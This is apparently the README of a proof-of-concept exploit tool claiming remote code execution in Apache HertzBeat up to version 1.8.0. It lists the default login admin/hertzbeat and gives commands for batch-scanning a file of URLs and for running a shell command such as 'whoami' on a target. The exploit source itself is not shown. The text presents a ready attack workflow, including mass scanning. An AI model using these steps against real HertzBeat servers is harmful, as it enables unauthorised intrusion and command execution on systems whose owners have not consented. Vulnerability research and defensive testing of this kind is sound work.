# Apache HertzBeat is licensed for Remote Code Execution (RCE).

[English](README.md) | [简体中文](README_zh.md)

You can log in using the default username and password `admin`, `hertzbeat` to verify this vulnerability.

Affected Versions: <= `1.8.0`

Script Usage: 

Batch Scan

```bash
python3 exploit.py scan -f url.txt
```

Command Execution:

``` bash
python3 exploit.py exp -u "http://127.0.0.1:1157" "whoami"
```

> It's worth noting that it has a minimum delay of 10 seconds for data retrieval.
